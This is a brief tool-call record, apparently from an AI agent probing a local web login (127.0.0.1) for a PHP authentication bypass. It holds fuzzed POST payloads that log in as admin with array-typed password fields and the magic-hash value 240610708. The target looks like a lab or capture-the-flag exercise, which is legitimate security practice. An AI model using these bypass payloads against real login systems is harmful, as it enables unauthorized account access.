# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"fuzztag":true,"max-requests":3,"method":"POST","packet":"POST /index.php HTTP/1.1\r\nHost: 127.0.0.1:32879\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: {{int::row(34|15|17)}}\r\n\r\n{{list::row(password[]=1\u0026username=admin\u0026password[]=2|password=240610708\u0026username=admin|password[]=\u0026username=admin)}}"},"identifier":"array_password_test"}
```

